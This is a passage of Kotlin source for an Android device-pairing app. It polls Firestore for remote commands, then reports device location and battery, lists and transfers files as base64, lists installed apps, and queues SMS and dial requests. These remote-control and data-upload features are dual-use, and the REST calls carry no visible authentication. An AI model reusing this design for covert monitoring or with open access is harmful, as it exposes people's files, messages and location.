            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/dial_requests?documentId=$requestId"
            val request = Request.Builder()
                .url(url)
                .post(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(request).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST peer dial failed: ${t.message}")
            false
        }
    }

    private fun writeOutgoingRequestViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        requestId: String,
        recipient: String,
        body: String
    ): Boolean {
        return try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date())
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", requestId))
                put("recipient", JSONObject().put("stringValue", recipient))
                put("body", JSONObject().put("stringValue", body))
                put("status", JSONObject().put("stringValue", "PENDING"))
                put("createdAt", JSONObject().put("timestampValue", nowIso))
            }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/outgoing_requests?documentId=$requestId"
            val request = Request.Builder()
                .url(url)
                .post(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(request).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST peer SMS failed: ${t.message}")
            false
        }
    }

    private fun startConnectedDevicesRestPolling(
        projectId: String,
        databaseId: String,
        onUpdated: (List<ConnectedPeerDevice>) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val items = mutableListOf<ConnectedPeerDevice>()
                    var pageToken: String? = null
                    var pageCalls = 0
                    do {
                        val tokenQuery = if (!pageToken.isNullOrBlank()) {
                            "&pageToken=${java.net.URLEncoder.encode(pageToken, "UTF-8")}"
                        } else ""
                        val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$HUB_SESSION_ID/devices?pageSize=100$tokenQuery"
                        val request = Request.Builder().url(url).get().build()
                        var nextToken: String? = null
                        var succeeded = false
                        httpClient.newCall(request).execute().use { response ->
                            if (response.isSuccessful) {
                                succeeded = true
                                val body = response.body?.string()
                                if (!body.isNullOrBlank()) {
                                    val json = JSONObject(body)
                                    nextToken = json.optString("nextPageToken").takeIf { it.isNotBlank() }
                                    val docs = json.optJSONArray("documents")
                                    if (docs != null) {
                                        for (i in 0 until docs.length()) {
                                            val docObj = docs.optJSONObject(i) ?: continue
                                            val docId = docObj.optString("name").substringAfterLast('/')
                                            val fields = docObj.optJSONObject("fields") ?: continue
                                            val dId = fields.optJSONObject("deviceId")?.optString("stringValue")?.takeIf { it.isNotBlank() } ?: docId
                                            val dName = fields.optJSONObject("deviceName")?.optString("stringValue")?.takeIf { it.isNotBlank() } ?: continue
                                            val sId = fields.optJSONObject("sessionId")?.optString("stringValue")?.takeIf { it.isNotBlank() } ?: continue
                                            val platform = fields.optJSONObject("platform")?.optString("stringValue") ?: "ANDROID"
                                            val battery = fields.optJSONObject("batteryLevel")?.optString("integerValue")?.toIntOrNull()?.coerceIn(-1, 100) ?: -1
                                            val charging = fields.optJSONObject("isCharging")?.optBoolean("booleanValue") ?: false
                                            val onlineFlag = fields.optJSONObject("isOnline")?.optBoolean("booleanValue") ?: false
                                            val appVersion = fields.optJSONObject("appVersion")?.optString("stringValue") ?: "1.0"
                                            val osVersion = fields.optJSONObject("osVersion")?.optString("stringValue") ?: ""
                                            val firstInstalledAtMs = fields.optJSONObject("firstInstalledAtMs")?.optString("integerValue")?.toLongOrNull()?.coerceAtLeast(0L) ?: 0L
                                            val updatedMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                                            val lastSeenMs = fields.optJSONObject("lastSeenMs")?.optString("integerValue")?.toLongOrNull()?.coerceAtLeast(0L) ?: updatedMs
                                            val effectiveSeenMs = maxOf(updatedMs, lastSeenMs)
                                            val isPaired = if (fields.has("isPaired")) {
                                                fields.optJSONObject("isPaired")?.optBoolean("booleanValue") ?: false
                                            } else {
                                                !sId.startsWith("pulse_pair_dev_")
                                            }
                                            val isRecentlySeen = onlineFlag && (effectiveSeenMs == 0L || (System.currentTimeMillis() - effectiveSeenMs) <= 180_000L)
                                            val latObj = fields.optJSONObject("latitude")
                                            val lat = (latObj?.opt("doubleValue") as? Number)?.toDouble()
                                                ?: latObj?.optString("integerValue")?.toDoubleOrNull()
                                            val lngObj = fields.optJSONObject("longitude")
                                            val lng = (lngObj?.opt("doubleValue") as? Number)?.toDouble()
                                                ?: lngObj?.optString("integerValue")?.toDoubleOrNull()
                                            val locLabel = fields.optJSONObject("locationLabel")?.optString("stringValue")?.takeIf { it.isNotBlank() }
                                            val locEnabled = fields.optJSONObject("locationEnabled")?.optBoolean("booleanValue") ?: (lat != null && lng != null)
                                            val accObj = fields.optJSONObject("locationAccuracyM")
                                            val locAcc = (accObj?.opt("doubleValue") as? Number)?.toDouble()
                                                ?: accObj?.optString("integerValue")?.toDoubleOrNull()
                                            items.add(
                                                ConnectedPeerDevice(
                                                    deviceId = dId,
                                                    deviceName = dName,
                                                    sessionId = sId,
                                                    platform = platform,
                                                    batteryLevel = battery,
                                                    isCharging = charging,
                                                    isOnline = isRecentlySeen,
                                                    appVersion = appVersion,
                                                    updatedAtMs = effectiveSeenMs,
                                                    latitude = lat?.takeIf { it in -90.0..90.0 },
                                                    longitude = lng?.takeIf { it in -180.0..180.0 },
                                                    locationLabel = locLabel,
                                                    locationEnabled = locEnabled,
                                                    locationAccuracyM = locAcc,
                                                    osVersion = osVersion,
                                                    firstInstalledAtMs = firstInstalledAtMs,
                                                    lastSeenMs = lastSeenMs,
                                                    isPaired = isPaired
                                                )
                                            )
                                        }
                                    }
                                }
                            }
                        }
                        pageToken = if (succeeded) nextToken else null
                        pageCalls++
                    } while (!pageToken.isNullOrBlank() && pageCalls < 5 && !cancelled.get())

                    if (items.isNotEmpty()) {
                        val sorted = deduplicateConnectedPeerDevices(items)
                        withContext(Dispatchers.Main) {
                            if (!cancelled.get()) onUpdated(sorted)
                        }
                    }
                } catch (t: Throwable) {
                    Log.w(TAG, "Connected devices REST poll error: ${t.message}")
                }
                delay(4000)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    // -------------------------------------------------------------------------
    // Remote Mobile File Manager Bridge (`file_manager/live` & `file_manager/transfer`)
    // -------------------------------------------------------------------------

    fun listenToFileManagerCommands(
        context: Context,
        sessionId: String,
        onCommand: (RemoteFileManagerCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("file_manager")
                        .document("live")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "File manager listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startFileManagerRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val cmd = snapshot.getString("command")?.trim() ?: "NONE"
                            val cmdSeq = snapshot.getLong("commandSeq") ?: 0L
                            val targetRootId = snapshot.getString("targetRootId")
                            val targetPath = snapshot.getString("targetPath")
                            val targetFileId = snapshot.getString("targetFileId")
                            val targetName = snapshot.getString("targetName")
                            val status = snapshot.getString("status")?.trim() ?: "IDLE"
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(
                                RemoteFileManagerCommand(
                                    command = cmd,
                                    commandSeq = cmdSeq,
                                    targetRootId = targetRootId,
                                    targetPath = targetPath,
                                    targetFileId = targetFileId,
                                    targetName = targetName,
                                    status = status,
                                    updatedAtMs = updatedAtMs
                                )
                            )
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach file manager listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }
        return startFileManagerRestPolling(projectId, dbId, sessionId, onCommand)
    }

    suspend fun publishFileManagerSnapshot(
        context: Context,
        sessionId: String? = null,
        snapshot: com.example.telephony.DirectoryBrowseResult
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = getDeviceDisplayName().take(120)

        val payload = hashMapOf<String, Any>(
            "id" to "live",
            "status" to snapshot.status,
            "hasFolderAccess" to snapshot.hasFolderAccess,
            "rootsJson" to snapshot.rootsJson.take(49_500),
            "currentRootId" to snapshot.currentRootId.take(160),
            "currentRootName" to snapshot.currentRootName.take(200),
            "currentPath" to snapshot.currentPath.take(1000),
            "breadcrumbsJson" to snapshot.breadcrumbsJson.take(19_500),
            "entriesJson" to snapshot.entriesJson.take(295_000),
            "totalFolders" to snapshot.totalFolders.coerceIn(0, 100_000),
            "totalFiles" to snapshot.totalFiles.coerceIn(0, 100_000),
            "totalBytes" to snapshot.totalBytes.coerceAtLeast(0L),
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        if (!snapshot.errorMessage.isNullOrBlank()) {
            payload["errorMessage"] = snapshot.errorMessage.take(380)
        }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("file_manager")
                        .document("live")
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore file_manager snapshot write error: ${e.message}")
                }
            }
        }
        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeFileManagerSnapshotViaRest(projectId, dbId, targetSession, deviceName, snapshot)
        }
        ok
    }

    fun listenToFileTransferCommands(
        context: Context,
        sessionId: String,
        onCommand: (RemoteFileTransferCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("file_manager")
                        .document("transfer")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                if (restFallback == null) {
                                    restFallback = startFileTransferRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val cmd = snapshot.getString("command")?.trim() ?: "NONE"
                            val cmdSeq = snapshot.getLong("commandSeq") ?: 0L
                            val direction = snapshot.getString("direction")?.trim() ?: "PHONE_TO_WEB"
                            val targetRootId = snapshot.getString("targetRootId")
                            val targetFileId = snapshot.getString("targetFileId")
                            val targetPath = snapshot.getString("targetPath")
                            val fileName = snapshot.getString("fileName") ?: "file"
                            val mimeType = snapshot.getString("mimeType") ?: "application/octet-stream"
                            val base64Data = snapshot.getString("base64Data")
                            val status = snapshot.getString("status")?.trim() ?: "IDLE"
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(
                                RemoteFileTransferCommand(
                                    command = cmd,
                                    commandSeq = cmdSeq,
                                    direction = direction,
                                    targetRootId = targetRootId,
                                    targetFileId = targetFileId,
                                    targetPath = targetPath,
                                    fileName = fileName,
                                    mimeType = mimeType,
                                    base64Data = base64Data,
                                    status = status,
                                    updatedAtMs = updatedAtMs
                                )
                            )
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach file transfer listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }
        return startFileTransferRestPolling(projectId, dbId, sessionId, onCommand)
    }

    suspend fun publishFileTransferResult(
        context: Context,
        sessionId: String? = null,
        status: String,
        direction: String = "PHONE_TO_WEB",
        fileName: String,
        mimeType: String = "application/octet-stream",
        sizeBytes: Long = 0L,
        base64Data: String? = null,
        transferSeq: Long = System.currentTimeMillis(),
        isPreviewImage: Boolean = false,
        errorMessage: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = getDeviceDisplayName().take(120)

        val payload = hashMapOf<String, Any>(
            "id" to "transfer",
            "command" to "NONE",
            "direction" to direction,
            "fileName" to fileName.take(250),
            "mimeType" to mimeType.take(120),
            "sizeBytes" to sizeBytes.coerceAtLeast(0L),
            "transferSeq" to transferSeq.coerceAtLeast(0L),
            "status" to status,
            "isPreviewImage" to isPreviewImage,
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        if (base64Data != null && base64Data.length <= 740_000) {
            payload["base64Data"] = base64Data
        }
        if (!errorMessage.isNullOrBlank()) {
            payload["errorMessage"] = errorMessage.take(380)
        }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("file_manager")
                        .document("transfer")
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore file_manager transfer write error: ${e.message}")
                }
            }
        }
        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeFileTransferResultViaRest(
                projectId, dbId, targetSession, deviceName,
                status, direction, fileName, mimeType, sizeBytes,
                base64Data?.takeIf { it.length <= 740_000 }, transferSeq, isPreviewImage, errorMessage
            )
        }
        ok
    }

    private fun startFileManagerRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (RemoteFileManagerCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/file_manager/live"
                    httpClient.newCall(Request.Builder().url(url).get().build()).execute().use { resp ->
                        if (resp.isSuccessful) {
                            val body = resp.body?.string()
                            if (!body.isNullOrBlank()) {
                                val fields = JSONObject(body).optJSONObject("fields")
                                if (fields != null) {
                                    val cmd = RemoteFileManagerCommand(
                                        command = fields.optJSONObject("command")?.optString("stringValue") ?: "NONE",
                                        commandSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L,
                                        targetRootId = fields.optJSONObject("targetRootId")?.optString("stringValue"),
                                        targetPath = fields.optJSONObject("targetPath")?.optString("stringValue"),
                                        targetFileId = fields.optJSONObject("targetFileId")?.optString("stringValue"),
                                        targetName = fields.optJSONObject("targetName")?.optString("stringValue"),
                                        status = fields.optJSONObject("status")?.optString("stringValue") ?: "IDLE",
                                        updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                                    )
                                    withContext(Dispatchers.Main) {
                                        if (!cancelled.get()) onCommand(cmd)
                                    }
                                }
                            }
                        }
                    }
                } catch (_: Throwable) {}
                delay(2000)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun startFileTransferRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (RemoteFileTransferCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/file_manager/transfer"
                    httpClient.newCall(Request.Builder().url(url).get().build()).execute().use { resp ->
                        if (resp.isSuccessful) {
                            val body = resp.body?.string()
                            if (!body.isNullOrBlank()) {
                                val fields = JSONObject(body).optJSONObject("fields")
                                if (fields != null) {
                                    val cmd = RemoteFileTransferCommand(
                                        command = fields.optJSONObject("command")?.optString("stringValue") ?: "NONE",
                                        commandSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L,
                                        direction = fields.optJSONObject("direction")?.optString("stringValue") ?: "PHONE_TO_WEB",
                                        targetRootId = fields.optJSONObject("targetRootId")?.optString("stringValue"),
                                        targetFileId = fields.optJSONObject("targetFileId")?.optString("stringValue"),
                                        targetPath = fields.optJSONObject("targetPath")?.optString("stringValue"),
                                        fileName = fields.optJSONObject("fileName")?.optString("stringValue") ?: "file",
                                        mimeType = fields.optJSONObject("mimeType")?.optString("stringValue") ?: "application/octet-stream",
                                        base64Data = fields.optJSONObject("base64Data")?.optString("stringValue"),
                                        status = fields.optJSONObject("status")?.optString("stringValue") ?: "IDLE",
                                        updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                                    )
                                    withContext(Dispatchers.Main) {
                                        if (!cancelled.get()) onCommand(cmd)
                                    }
                                }
                            }
                        }
                    }
                } catch (_: Throwable) {}
                delay(2000)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun writeFileManagerSnapshotViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        snapshot: com.example.telephony.DirectoryBrowseResult
    ): Boolean {
        return try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val maskPaths = mutableListOf(
                "id", "status", "hasFolderAccess", "rootsJson",
                "currentRootId", "currentRootName", "currentPath",
                "breadcrumbsJson", "entriesJson", "totalFolders",
                "totalFiles", "totalBytes", "deviceName", "updatedAt"
            )
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "live"))
                put("status", JSONObject().put("stringValue", snapshot.status))
                put("hasFolderAccess", JSONObject().put("booleanValue", snapshot.hasFolderAccess))
                put("rootsJson", JSONObject().put("stringValue", snapshot.rootsJson.take(49_500)))
                put("currentRootId", JSONObject().put("stringValue", snapshot.currentRootId.take(160)))
                put("currentRootName", JSONObject().put("stringValue", snapshot.currentRootName.take(200)))
                put("currentPath", JSONObject().put("stringValue", snapshot.currentPath.take(1000)))
                put("breadcrumbsJson", JSONObject().put("stringValue", snapshot.breadcrumbsJson.take(19_500)))
                put("entriesJson", JSONObject().put("stringValue", snapshot.entriesJson.take(295_000)))
                put("totalFolders", JSONObject().put("integerValue", snapshot.totalFolders.toString()))
                put("totalFiles", JSONObject().put("integerValue", snapshot.totalFiles.toString()))
                put("totalBytes", JSONObject().put("integerValue", snapshot.totalBytes.toString()))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", isoFormat.format(Date())))
                if (!snapshot.errorMessage.isNullOrBlank()) {
                    put("errorMessage", JSONObject().put("stringValue", snapshot.errorMessage.take(380)))
                    maskPaths.add("errorMessage")
                }
            }
            val mask = maskPaths.joinToString("&") { "updateMask.fieldPaths=$it" }
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/file_manager/live?$mask"
            val req = Request.Builder()
                .url(url)
                .patch(JSONObject().put("fields", fields).toString().toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(req).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST file_manager snapshot failed: ${t.message}")
            false
        }
    }

    private fun writeFileTransferResultViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        status: String,
        direction: String,
        fileName: String,
        mimeType: String,
        sizeBytes: Long,
        base64Data: String?,
        transferSeq: Long,
        isPreviewImage: Boolean,
        errorMessage: String?
    ): Boolean {
        return try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val maskPaths = mutableListOf(
                "id", "command", "direction", "fileName", "mimeType",
                "sizeBytes", "transferSeq", "status", "isPreviewImage",
                "deviceName", "updatedAt"
            )
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "transfer"))
                put("command", JSONObject().put("stringValue", "NONE"))
                put("direction", JSONObject().put("stringValue", direction))
                put("fileName", JSONObject().put("stringValue", fileName.take(250)))
                put("mimeType", JSONObject().put("stringValue", mimeType.take(120)))
                put("sizeBytes", JSONObject().put("integerValue", sizeBytes.coerceAtLeast(0L).toString()))
                put("transferSeq", JSONObject().put("integerValue", transferSeq.coerceAtLeast(0L).toString()))
                put("status", JSONObject().put("stringValue", status))
                put("isPreviewImage", JSONObject().put("booleanValue", isPreviewImage))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", isoFormat.format(Date())))
                if (base64Data != null) {
                    put("base64Data", JSONObject().put("stringValue", base64Data))
                    maskPaths.add("base64Data")
                }
                if (!errorMessage.isNullOrBlank()) {
                    put("errorMessage", JSONObject().put("stringValue", errorMessage.take(380)))
                    maskPaths.add("errorMessage")
                }
            }
            val mask = maskPaths.joinToString("&") { "updateMask.fieldPaths=$it" }
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/file_manager/transfer?$mask"
            val req = Request.Builder()
                .url(url)
                .patch(JSONObject().put("fields", fields).toString().toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(req).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST file_manager transfer failed: ${t.message}")
            false
        }
    }

    fun listenToDeviceAppsCommands(
        context: Context,
        sessionId: String,
        onCommand: (RemoteDeviceAppCommand) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("apps")
                        .document("live")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                if (restFallback == null) {
                                    restFallback = startDeviceAppsRestPolling(projectId, dbId, sessionId, onCommand)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val cmd = snapshot.getString("command")?.trim() ?: "NONE"
                            val cmdSeq = snapshot.getLong("commandSeq") ?: 0L
                            val targetPackage = snapshot.getString("targetPackage")
                            val targetUrl = snapshot.getString("targetUrl")
                            val updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            onCommand(
                                RemoteDeviceAppCommand(
                                    command = cmd,
                                    commandSeq = cmdSeq,
                                    targetPackage = targetPackage,
                                    targetUrl = targetUrl,
                                    updatedAtMs = updatedAtMs
                                )
                            )
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach device apps listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }
        return startDeviceAppsRestPolling(projectId, dbId, sessionId, onCommand)
    }

    suspend fun publishDeviceAppsSnapshot(
        context: Context,
        sessionId: String? = null,
        snapshot: com.example.telephony.DeviceAppsSnapshot
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = getDeviceDisplayName().take(120)

        val payload = hashMapOf<String, Any>(
            "id" to "live",
            "command" to "NONE",
            "status" to snapshot.status,
            "lockedPackagesJson" to snapshot.lockedPackagesJson.take(49_500),
            "appsJson" to snapshot.appsJson.take(345_000),
            "totalApps" to snapshot.totalApps.coerceIn(0, 5000),
            "userAppsCount" to snapshot.userAppsCount.coerceIn(0, 5000),
            "systemAppsCount" to snapshot.systemAppsCount.coerceIn(0, 5000),
            "lockedCount" to snapshot.lockedPackages.size.coerceIn(0, 5000),
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        if (!snapshot.lastActionPackage.isNullOrBlank()) {
            payload["lastActionPackage"] = snapshot.lastActionPackage.take(200)
        }
        if (!snapshot.lastActionStatus.isNullOrBlank()) {
            payload["lastActionStatus"] = snapshot.lastActionStatus.take(290)
        }
        if (!snapshot.errorMessage.isNullOrBlank()) {
            payload["errorMessage"] = snapshot.errorMessage.take(380)
        }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("apps")
                        .document("live")
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore device apps snapshot write error: ${e.message}")
                }
            }
        }
        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeDeviceAppsSnapshotViaRest(projectId, dbId, targetSession, deviceName, snapshot)
        }
        ok
    }

    private fun startDeviceAppsRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (RemoteDeviceAppCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/apps/live"
                    httpClient.newCall(Request.Builder().url(url).get().build()).execute().use { resp ->
                        if (resp.isSuccessful) {
                            val body = resp.body?.string()
                            if (!body.isNullOrBlank()) {
                                val fields = JSONObject(body).optJSONObject("fields")
                                if (fields != null) {
                                    val cmd = RemoteDeviceAppCommand(
                                        command = fields.optJSONObject("command")?.optString("stringValue") ?: "NONE",
                                        commandSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L,
                                        targetPackage = fields.optJSONObject("targetPackage")?.optString("stringValue"),
                                        targetUrl = fields.optJSONObject("targetUrl")?.optString("stringValue"),
                                        updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                                    )
                                    withContext(Dispatchers.Main) {
                                        if (!cancelled.get()) onCommand(cmd)
                                    }
                                }
                            }
                        }
                    }
                } catch (_: Throwable) {}
                delay(2200)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun writeDeviceAppsSnapshotViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        snapshot: com.example.telephony.DeviceAppsSnapshot
    ): Boolean {
        return try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val maskPaths = mutableListOf(
                "id", "command", "status", "lockedPackagesJson", "appsJson",
                "totalApps", "userAppsCount", "systemAppsCount", "lockedCount",
                "deviceName", "updatedAt"
            )
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "live"))
                put("command", JSONObject().put("stringValue", "NONE"))
                put("status", JSONObject().put("stringValue", snapshot.status))
                put("lockedPackagesJson", JSONObject().put("stringValue", snapshot.lockedPackagesJson.take(49_500)))
                put("appsJson", JSONObject().put("stringValue", snapshot.appsJson.take(345_000)))
                put("totalApps", JSONObject().put("integerValue", snapshot.totalApps.coerceIn(0, 5000).toString()))
                put("userAppsCount", JSONObject().put("integerValue", snapshot.userAppsCount.coerceIn(0, 5000).toString()))
                put("systemAppsCount", JSONObject().put("integerValue", snapshot.systemAppsCount.coerceIn(0, 5000).toString()))
                put("lockedCount", JSONObject().put("integerValue", snapshot.lockedPackages.size.coerceIn(0, 5000).toString()))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", isoFormat.format(Date())))
                if (!snapshot.lastActionPackage.isNullOrBlank()) {
                    put("lastActionPackage", JSONObject().put("stringValue", snapshot.lastActionPackage.take(200)))
                    maskPaths.add("lastActionPackage")
                }
